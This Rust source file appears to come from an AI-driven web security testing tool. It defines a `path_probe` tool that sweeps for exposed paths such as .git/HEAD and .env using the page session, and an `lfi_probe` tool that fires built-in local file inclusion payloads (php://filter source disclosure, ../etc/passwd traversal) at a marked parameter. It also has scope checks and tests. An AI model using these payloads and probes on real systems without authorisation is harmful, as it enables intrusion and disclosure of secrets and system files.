//! Two tools:
//! - `path_probe`: fan common backup/disclosure paths against the active origin
//!   via in-page `fetch` (through the engine, so it carries the page session),
//!   flagging any path whose response differs from the "absent" baseline.
//! - `lfi_probe`: fire LFI payloads at a `§`-marked request through `send()`.

use std::sync::PoisonError;
use std::time::{Duration, Instant};

use rever_core::sweep::{ABSENT_MARKER, WORDLIST as DEFAULT_WORDLIST};
use rever_scope::scope::scope_block_for_url;
use rever_tools_api::sent::Fetching;
use rever_tools_api::tool::{BoxFuture, Tool, ToolContext, ToolDef};
use rever_tools_api::utils::{ToolResult, err, ok};
use rever_tools_http::{
    STOPPED, build_request_spec, count_answer_of_page, restore_marker, send, unless_stopped,
};
use serde_json::{Value, json};

use crate::args::{strings, text, validate};
use crate::common::{apply_payload, mark_param, random_nonce};
use crate::{pretty, schema};

const SEND_TIMEOUT: Duration = Duration::from_secs(15);
/// The whole path sweep is bounded, as the TypeScript's `Date.now() + 120_000`.
const SWEEP_BUDGET: Duration = Duration::from_secs(120);

const LFI_TEMPLATES: &[&str] = &[
    // php://filter source disclosure variants
    "php://filter/convert.base64-encode/resource=index",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=string.rot13/resource=index.php",
    // Path traversal
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
];

/// A probed path is interesting when its response differs from the app's
/// "absent" baseline (a random nonexistent path) — surfacing an authed 400 or a
/// proxy 403 on an unlinked endpoint, not just 2xx. Falls back to the plain
/// 2xx/3xx heuristic when the baseline probe itself failed. A 429 is no answer about a path.
pub fn is_interesting_status(status: u64, baseline_status: u64) -> bool {
    if matches!(status, 0 | 429) {
        return false;
    }
    if !matches!(baseline_status, 0 | 429) {
        return status != baseline_status;
    }
    (200..400).contains(&status) && status != 301 && status != 302
}

pub struct PathProbe;

impl Tool for PathProbe {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "path_probe",
            "Probe common backup/disclosure paths (.git/HEAD, .env, *.swp, server-status, sourcemaps, wp-config). The page in the selected tab fetches them, so open the target there first: for another origin, and for a path that redirects, every status is 0. `interesting` marks a status other than that of a random absent path (where that one redirects, only 2xx and 3xx); where that one is 200 too, compare `length` and `contentType`. Paths go out one at a time, yours first, for at most 120 s; `skipped` counts those the page did not ask for or gave no answer to, as when it was left.",
            schema(
                json!({
                    "baseUrl": { "type": "string", "description": "e.g. https://target.com/. Defaults to active origin." },
                    "wordlist": { "type": "array", "items": { "type": "string" }, "description": "Your own paths, before the builtin ones" },
                    "useDefault": { "type": "boolean", "description": "Add the builtin list (default true)" }
                }),
                &[],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let use_default = args["useDefault"].as_bool().unwrap_or(true);

            // Origin: the given baseUrl, or `location.origin` from the active page.
            let origin = match text(&args, "baseUrl") {
                Some(url) => url.to_owned(),
                None => match ctx.browser.evaluate("location.origin").await {
                    Ok(Value::String(origin)) => origin,
                    Ok(_) => return err("could not resolve base URL"),
                    Err(_) => return err("no active page; supply baseUrl"),
                },
            };
            if origin.is_empty() {
                return err("could not resolve base URL");
            }
            let base = if origin.ends_with('/') {
                origin
            } else {
                format!("{origin}/")
            };

            let mut paths: Vec<String> = strings(&args, "wordlist").unwrap_or_default();
            if use_default {
                paths.extend(DEFAULT_WORDLIST.iter().map(|p| (*p).to_owned()));
            }
            let queue: Vec<String> = paths
                .iter()
                .map(|p| {
                    if p.starts_with("http") {
                        p.clone()
                    } else {
                        format!("{base}{}", p.trim_start_matches('/'))
                    }
                })
                .collect();
            // In-page fetch bypasses send(), so check scope up front.
            let baseline_url = format!("{base}{ABSENT_MARKER}{}", random_nonce());
            for u in std::iter::once(&baseline_url).chain(&queue) {
                if let Some(block) = scope_block_for_url(Some(u)) {
                    return err(block);
                }
            }

            // Learn the "absent" response so a real hidden path is one whose
            // status differs from it.
            let baseline = unless_stopped(fetch_status(ctx, &baseline_url)).await;
            let baseline_status = match baseline.unwrap_or_else(|| Err(STOPPED.to_owned())) {
                Ok(status) => status,
                Err(error) => {
                    return err(format!(
                        "no path was probed, since the page in the selected tab gave no answer: {error}. Open the target there first."
                    ));
                }
            };
            let answer = sweep(ctx, &base, &queue, baseline_status, SWEEP_BUDGET).await;
            ok(pretty(&answer))
        })
    }
}

/// Ask for each address of `queue`, one after the other, for as long as `budget` or until the
/// scan is stopped.
async fn sweep(
    ctx: &ToolContext,
    base: &str,
    queue: &[String],
    baseline_status: u64,
    budget: Duration,
) -> Value {
    let deadline = Instant::now() + budget;
    let mut results = Vec::with_capacity(queue.len());
    for u in queue {
        if Instant::now() > deadline {
            break;
        }
        let Some(answer) = unless_stopped(fetch_probe(ctx, u)).await else {
            break;
        };
        // The page gave no answer: that says nothing about the path.
        let Ok((status, length, content_type)) = answer else {
            continue;
        };
        let interesting = is_interesting_status(status, baseline_status);
        results.push(json!({
            "url": u,
            "status": status,
            "length": length,
            "contentType": content_type,
            "interesting": interesting,
        }));
    }
    // Interesting first (stable), as the TS sort does.
    results.sort_by(|a, b| b["interesting"].as_bool().cmp(&a["interesting"].as_bool()));

    let interesting = results
        .iter()
        .filter(|r| r["interesting"].as_bool() == Some(true))
        .count();
    json!({
        "baseUrl": base,
        "probed": results.len(),
        "skipped": queue.len() - results.len(),
        "interesting": interesting,
        "results": results,
    })
}

/// `fetch(u, {cache:'no-store', credentials:'include', redirect:'manual'})` in the page, returning
/// the status only (0 when the fetch fails), used for the baseline. `Err` when the page gave no
/// answer. What the cache has would come back as a 304 without a type in the captured traffic.
async fn fetch_status(ctx: &ToolContext, url: &str) -> Result<u64, String> {
    let expr = format!(
        "(async()=>{{try{{const r=await fetch({},{{cache:'no-store',credentials:'include',redirect:'manual'}});await r.arrayBuffer();return r.status}}catch(e){{return null}}}})()",
        json_str(url)
    );
    let _noted = Fetching::begin(ctx, url);
    let value = ctx.browser.evaluate(&expr).await?;
    Ok(status_of(&value))
}

/// The same `fetch` returning `{status, length, ct}`. `Err` when the page gave no answer.
async fn fetch_probe(ctx: &ToolContext, url: &str) -> Result<(u64, u64, String), String> {
    let expr = format!(
        "(async()=>{{try{{const r=await fetch({},{{cache:'no-store',credentials:'include',redirect:'manual'}});const buf=await r.arrayBuffer();return {{status:r.status,length:buf.byteLength,ct:r.headers.get('content-type')||''}}}}catch(e){{return null}}}})()",
        json_str(url)
    );
    let _noted = Fetching::begin(ctx, url);
    let value = ctx.browser.evaluate(&expr).await?;
    Ok((
        status_of(&value["status"]),
        value["length"].as_u64().unwrap_or(0),
        value["ct"].as_str().unwrap_or_default().to_owned(),
    ))
}

/// The status that a `fetch` of the page got, 0 when it failed. Counts the answer.
fn status_of(status: &Value) -> u64 {
    let status = status
        .as_u64()
        .and_then(|status| u16::try_from(status).ok());
    count_answer_of_page(status);
    status.unwrap_or(0).into()
}

/// `JSON.stringify(s)` for embedding a string literal in an evaluated expression.
fn json_str(s: &str) -> String {
    serde_json::to_string(s).unwrap_or_else(|_| "\"\"".to_owned())
}

pub struct LfiProbe;

impl Tool for LfiProbe {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "lfi_probe",
            "Try common LFI payloads (php://filter source disclosure, ../etc/passwd traversal) against a vulnerable URL parameter. The marker `§` is replaced with each payload.",
            schema(
                json!({
                    "requestId": { "type": "string", "description": "Base requestId with § marker in URL or body, or with the parameter named by `param`" },
                    "param": {
                        "type": "string",
                        "description": "Mark this query parameter or form field yourself; then the request needs no staged § marker"
                    },

                    "payloads": { "type": "array", "items": { "type": "string" }, "description": "Override default LFI payloads (max 500)" }
                }),
                &["requestId"],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let request_id = text(&args, "requestId").unwrap_or_default().to_owned();
            let mut base = {
                let store = ctx.traffic.lock().unwrap_or_else(PoisonError::into_inner);
                match build_request_spec(&store, Some(&request_id), None) {
                    Ok(spec) => restore_marker(spec),
                    Err(error) => return err(error),
                }
            };
            if let Some(param) = text(&args, "param")
                && !mark_param(&mut base.url, &mut base.body, param)
            {
                return err(format!(
                    "param {param} is neither a query parameter nor a form field of the request"
                ));
            }
            // lfi only injects the url or body; headers are not checked.
            if !base.url.contains('§') && !base.body.as_deref().unwrap_or_default().contains('§')
            {
                return err("marker § not found in request URL or body");
            }

            let list = strings(&args, "payloads")
                .filter(|list| !list.is_empty())
                .unwrap_or_else(|| LFI_TEMPLATES.iter().map(|p| (*p).to_owned()).collect());
            let list: Vec<String> = list.into_iter().take(500).collect();

            let mut results = Vec::with_capacity(list.len());
            for payload in &list {
                // form_body=false: url url-encoded, body raw — the TS lfi `sub`.
                let out = send(&apply_payload(&base, payload, false), SEND_TIMEOUT).await;
                results.push(json!({
                    "payload": payload,
                    "status": out.status,
                    "length": out.body.len(),
                    "preview": out.body.chars().take(200).collect::<String>(),
                }));
            }
            ok(pretty(&json!(results)))
        })
    }
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    use rever_tools_api::sent::PageFetches;
    use rever_tools_api::tool::Browser;

    use super::*;

    /// A page that is left after it ran so many scripts, and how many it was asked to run.
    struct Page(usize, AtomicUsize);

    impl Browser for Page {
        fn evaluate<'a>(&'a self, _: &'a str) -> BoxFuture<'a, Result<Value, String>> {
            let ran = self.1.fetch_add(1, Ordering::Relaxed) < self.0;
            Box::pin(async move {
                let answer = json!({ "status": 404, "length": 1, "ct": "text/html" });
                ran.then_some(answer)
                    .ok_or_else(|| "the tab is closed".to_owned())
            })
        }
    }

    /// A page that keeps the scripts it is asked to run.
    #[derive(Default)]
    struct Scripts(std::sync::Mutex<Vec<String>>);

    impl Browser for Scripts {
        fn evaluate<'a>(&'a self, script: &'a str) -> BoxFuture<'a, Result<Value, String>> {
            self.0.lock().unwrap().push(script.to_owned());
            Box::pin(async { Ok(Value::Null) })
        }
    }

    #[tokio::test]
    async fn a_path_is_asked_of_the_site_and_not_of_the_cache() {
        let page = Arc::new(Scripts::default());
        let ctx = ToolContext::new(Arc::default(), page.clone(), std::env::temp_dir());
        let url = "https://a.test/status";
        assert_eq!(fetch_status(&ctx, url).await, Ok(0));
        assert_eq!(fetch_probe(&ctx, url).await, Ok((0, 0, String::new())));
        let scripts = page.0.lock().unwrap();
        let asks = |script: &&String| script.contains("cache:'no-store'");
        assert_eq!((scripts.len(), scripts.iter().filter(asks).count()), (2, 2));
    }

    /// A scan that begins later tells these from the calls of the page.
    #[tokio::test]
    async fn a_search_notes_every_address_it_had_the_page_ask_for() {
        // The page answers for the measure and is left then.
        let ctx = with_page(1);
        let args = json!({ "baseUrl": "https://a.test/app", "wordlist": ["old", "https://b.test/x"], "useDefault": false });
        PathProbe.call(&ctx, args).await;
        let noted = ctx.state::<PageFetches>().all().into_iter();
        let noted: Vec<String> = noted.map(|fetch| fetch.url).collect();
        assert!(noted[0].starts_with(&format!("https://a.test/app/{ABSENT_MARKER}")));
        assert_eq!(noted[1..], ["https://a.test/app/old", "https://b.test/x"]);

        // The user stops the agent while the page has not answered.
        struct Silent;
        impl Browser for Silent {
            fn evaluate<'a>(&'a self, _: &'a str) -> BoxFuture<'a, Result<Value, String>> {
                Box::pin(std::future::pending())
            }
        }
        let ctx = ToolContext::new(Arc::default(), Arc::new(Silent), std::env::temp_dir());
        let mut call = Box::pin(fetch_probe(&ctx, "https://a.test/env"));
        let mut waits = std::task::Context::from_waker(std::task::Waker::noop());
        assert!(call.as_mut().poll(&mut waits).is_pending());
        drop(call);
        let kept = ctx.state::<PageFetches>().all();
        assert_eq!(
            (kept.len(), kept[0].url.as_str()),
            (1, "https://a.test/env")
        );
    }

    fn with_page(scripts: usize) -> ToolContext {
        let page = Page(scripts, AtomicUsize::new(0));
        ToolContext::new(Arc::default(), Arc::new(page), std::env::temp_dir())
    }

    /// The sweep also asks the base for a path that is not there, to compare the others with.
    #[tokio::test]
    #[expect(
        clippy::await_holding_lock,
        reason = "the guard keeps tests off the process-wide rules; a test runtime has one thread, so nothing else waits on it"
    )]
    async fn a_base_that_is_kept_out_is_not_asked_for_the_measure_either() {
        use rever_scope::scope_rules::{ScopeRules, clear_rules, set_rules};
        let _rules = crate::evidence::RULES
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        // A host no other test of this process sends to.
        set_rules(ScopeRules {
            include: Vec::new(),
            exclude: vec!["sweep.kept.example.test".to_owned()],
        });
        let args = json!({
            "baseUrl": "https://sweep.kept.example.test",
            "wordlist": ["https://sweep.open.example.test/a"],
            "useDefault": false,
        });
        let answer = PathProbe.call(&ToolContext::for_tests(), args).await;
        clear_rules();
        let text = format!("{:?}", answer.content);
        assert!(answer.is_error && text.contains("Out of scope"), "{text}");
    }

    /// The user stops the scan while a session sweeps: it asks for no other path, and does not
    /// wait for a page that gives no answer.
    #[tokio::test]
    async fn a_sweep_ends_with_the_scan_of_its_session() {
        use std::sync::atomic::AtomicBool;

        use rever_tools_api::caller::{AgentId, add_scan_session, as_own_agent, set_scan_stop};

        /// A page that answers so many scripts and stops the scan with the last one. The one
        /// after that gets no answer when it `hangs`.
        struct Stops(AtomicUsize, usize, Arc<AtomicBool>, bool);
        impl Browser for Stops {
            fn evaluate<'a>(&'a self, _: &'a str) -> BoxFuture<'a, Result<Value, String>> {
                let ran = self.0.fetch_add(1, Ordering::Relaxed) + 1;
                Box::pin(async move {
                    if ran == self.1 {
                        self.2.store(true, Ordering::Relaxed);
                        if self.3 {
                            std::future::pending::<()>().await;
                        }
                    }
                    Ok(json!({ "status": 404, "length": 1, "ct": "text/html" }))
                })
            }
        }

        add_scan_session(900_041, Some(7));
        for (last, hangs) in [(1, true), (3, false), (3, true)] {
            let stop = Arc::new(AtomicBool::new(false));
            set_scan_stop(stop.clone());
            let page = Arc::new(Stops(AtomicUsize::new(0), last, stop, hangs));
            let ctx = ToolContext::new(Arc::default(), page.clone(), std::env::temp_dir());
            let args = json!({ "baseUrl": "https://a.test/" });
            let call = PathProbe.call(&ctx, args);
            let call = as_own_agent(AgentId::own("pid:900041:7"), call);
            let ended = tokio::time::timeout(Duration::from_secs(5), call).await;
            set_scan_stop(Arc::default());
            assert!(ended.is_ok(), "the sweep went on after {last} ({hangs})");
            assert_eq!(page.0.load(Ordering::Relaxed), last, "{hangs}");
        }
    }

    /// A path that was never asked for must not read as one that is not there.
    #[tokio::test]
    async fn a_sweep_says_how_many_paths_it_left_out() {
        let queue =
            [".git/HEAD", ".env", "server-status"].map(|path| format!("https://a.test/{path}"));
        let ctx = with_page(100);
        let cut = sweep(&ctx, "https://a.test/", &queue, 404, Duration::ZERO).await;
        let count = |answer: &Value, key: &str| answer[key].as_u64().unwrap();
        assert!(count(&cut, "skipped") > 0, "{cut}");
        assert_eq!(count(&cut, "probed") + count(&cut, "skipped"), 3);
        let whole = sweep(&ctx, "https://a.test/", &queue, 404, SWEEP_BUDGET).await;
        assert_eq!((count(&whole, "probed"), count(&whole, "skipped")), (3, 0));
        // The page is left after the first path.
        let left = sweep(&with_page(1), "https://a.test/", &queue, 404, SWEEP_BUDGET).await;
        assert_eq!((count(&left, "probed"), count(&left, "skipped")), (1, 2));
        // Without a page there is nothing to say.
        let args = json!({ "baseUrl": "https://a.test/" });
        let none = PathProbe.call(&ToolContext::for_tests(), args).await;
        assert!(none.is_error, "{:?}", none.content);
    }

    #[test]
    fn status_different_from_baseline_is_interesting() {
        // With a baseline, anything different is interesting (authed 400, proxy 403).
        assert!(is_interesting_status(403, 404));
        assert!(is_interesting_status(400, 404));
        assert!(!is_interesting_status(404, 404));
        assert!(!is_interesting_status(0, 404));
    }

    #[test]
    fn a_site_that_is_busy_says_nothing_about_a_path() {
        assert!(!is_interesting_status(429, 404));
        assert!(!is_interesting_status(404, 429));
        assert!(is_interesting_status(200, 429));
    }

    #[test]
    fn without_baseline_only_2xx_3xx_are_interesting() {
        assert!(is_interesting_status(200, 0));
        assert!(is_interesting_status(304, 0));
        assert!(!is_interesting_status(301, 0));
        assert!(!is_interesting_status(302, 0));
        assert!(!is_interesting_status(404, 0));
        assert!(!is_interesting_status(500, 0));
    }

    #[test]
    fn default_wordlist_and_lfi_templates() {
        assert!(DEFAULT_WORDLIST.contains(&".git/HEAD"));
        assert!(DEFAULT_WORDLIST.contains(&".env"));
        assert_eq!(LFI_TEMPLATES.len(), 6);
        assert!(LFI_TEMPLATES[0].starts_with("php://filter"));
    }
}
